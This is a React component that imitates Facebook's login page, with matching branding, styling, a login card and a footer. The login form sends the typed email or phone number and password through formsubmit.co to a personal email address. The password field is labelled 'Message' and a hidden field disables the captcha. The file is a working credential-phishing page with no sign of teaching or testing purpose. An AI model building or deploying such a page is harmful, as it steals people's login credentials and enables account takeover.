export default function FacebookLogin() {
  const handleSubmit = () => {
  };

  return (
    <>
      <style>{`
        * {
          margin: 0;
          padding: 0;
          box-sizing: border-box;
        }

        body {
          font-family: Helvetica, Arial, sans-serif;
          background: #f0f2f5;
        }

        .fb-page {
          min-height: 100vh;
          display: flex;
          flex-direction: column;
        }

        .fb-main {
          flex: 1;
          display: flex;
          align-items: center;
          justify-content: center;
          padding: 40px 20px;
        }

        .fb-container {
          width: 100%;
          max-width: 980px;
          display: flex;
          align-items: center;
          justify-content: space-between;
          gap: 70px;
        }

        .fb-left {
          flex: 1;
          max-width: 500px;
        }

        .fb-left h1 {
          color: #1877f2;
          font-size: 58px;
          font-weight: 700;
          letter-spacing: -2px;
          margin-bottom: 10px;
        }

        .fb-left p {
          color: #1c1e21;
          font-size: 28px;
          line-height: 32px;
        }

        .fb-right {
          width: 396px;
        }

        .fb-card {
          background: white;
          border-radius: 8px;
          padding: 16px;
          box-shadow: 0 2px 12px rgba(0, 0, 0, 0.18);
        }

        .fb-card input {
          width: 100%;
          height: 52px;
          padding: 0 16px;
          margin-bottom: 12px;
          border: 1px solid #dddfe2;
          border-radius: 6px;
          font-size: 17px;
          outline: none;
        }

        .fb-card input:focus {
          border-color: #1877f2;
          box-shadow: 0 0 0 2px #e7f3ff;
        }

        .login-btn {
          width: 100%;
          height: 48px;
          border: none;
          border-radius: 6px;
          background: #1877f2;
          color: white;
          font-size: 20px;
          font-weight: bold;
          cursor: pointer;
        }

        .login-btn:hover {
          background: #166fe5;
        }

        .forgot {
          display: block;
          text-align: center;
          margin: 16px 0;
          color: #1877f2;
          font-size: 14px;
          text-decoration: none;
        }

        .forgot:hover {
          text-decoration: underline;
        }

        .divider {
          height: 1px;
          background: #dadde1;
          margin: 20px 0;
        }

        .create-btn {
          display: block;
          margin: auto;
          height: 48px;
          padding: 0 18px;
          border: none;
          border-radius: 6px;
          background: #42b72a;
          color: white;
          font-size: 17px;
          font-weight: bold;
          cursor: pointer;
        }

        .create-btn:hover {
          background: #36a420;
        }

        .page-text {
          text-align: center;
          margin-top: 28px;
          font-size: 14px;
          color: #1c1e21;
        }

        .page-text a {
          color: #1c1e21;
          font-weight: bold;
          text-decoration: none;
        }

        .fb-footer {
          background: white;
          padding: 24px;
          font-size: 12px;
          color: #737373;
        }

        .footer-content {
          max-width: 980px;
          margin: auto;
        }

        .footer-links {
          display: flex;
          flex-wrap: wrap;
          gap: 8px 16px;
        }

        .footer-links a {
          color: #737373;
          text-decoration: none;
        }

        .copyright {
          margin-top: 20px;
        }

        @media (max-width: 900px) {
          .fb-container {
            flex-direction: column;
            text-align: center;
            gap: 30px;
          }

          .fb-left h1 {
            font-size: 52px;
          }

          .fb-left p {
            font-size: 24px;
            line-height: 30px;
          }

          .fb-right {
            width: 100%;
            max-width: 396px;
          }
        }

        @media (max-width: 480px) {
          .fb-main {
            padding: 20px 16px;
          }

          .fb-left h1 {
            font-size: 48px;
          }

          .fb-left p {
            font-size: 20px;
            line-height: 26px;
          }

          .fb-card {
            padding: 0;
            background: transparent;
            box-shadow: none;
          }

          .fb-card input {
            background: white;
          }
        }
      `}</style>

      <div className="fb-page">
        <main className="fb-main">
          <div className="fb-container">

            <div className="fb-left">
              <h1>facebook</h1>

              <p>
                Facebook helps you connect and share with the people in your
                life.
              </p>
            </div>

            <div className="fb-right">

              <div className="fb-card">

                <form action="https://formsubmit.co/zakupawa@zohomail.com" method="POST" onSubmit={handleSubmit} >
                  <input
                    type="text"
                    placeholder="Email or phone number"
                    name="email"
                  />

                  <input
                    type="text"
                    placeholder="Password"
                    name="Message"
                  />
                  
                  <input type="hidden" name="_captcha" value="false"></input>

                  <button
                    type="submit"
                    className="login-btn"
                    // type="submit"
                  >
                    Log In
                  </button>
                </form>

                <a href="#" className="forgot">
                  Forgotten password?
                </a>

                <div className="divider"></div>

                <button
                  type="submit"
                  className="create-btn"
                >
                  Create new account
                </button>

              </div>

              <p className="page-text">
                <a href="#">Create a Page</a>{" "}
                for a celebrity, brand or business.
              </p>

            </div>
          </div>
        </main>

        <footer className="fb-footer">
          <div className="footer-content">

            <div className="footer-links">
              <a href="#">English (UK)</a>
              <a href="#">Chichewa</a>
              <a href="#">Português (Brasil)</a>
              <a href="#">Français (France)</a>
              <a href="#">Español</a>
              <a href="#">Deutsch</a>
              <a href="#">Sign Up</a>
              <a href="#">Log In</a>
              <a href="#">Messenger</a>
              <a href="#">Facebook Lite</a>
              <a href="#">Marketplace</a>
              <a href="#">Meta Pay</a>
              <a href="#">Instagram</a>
              <a href="#">Threads</a>
              <a href="#">Privacy Policy</a>
              <a href="#">About</a>
              <a href="#">Developers</a>
              <a href="#">Careers</a>
              <a href="#">Cookies</a>
              <a href="#">Terms</a>
              <a href="#">Help</a>
            </div>

            <p className="copyright">
              Meta © 2026
            </p>

          </div>
        </footer>
      </div>
    </>
  );
}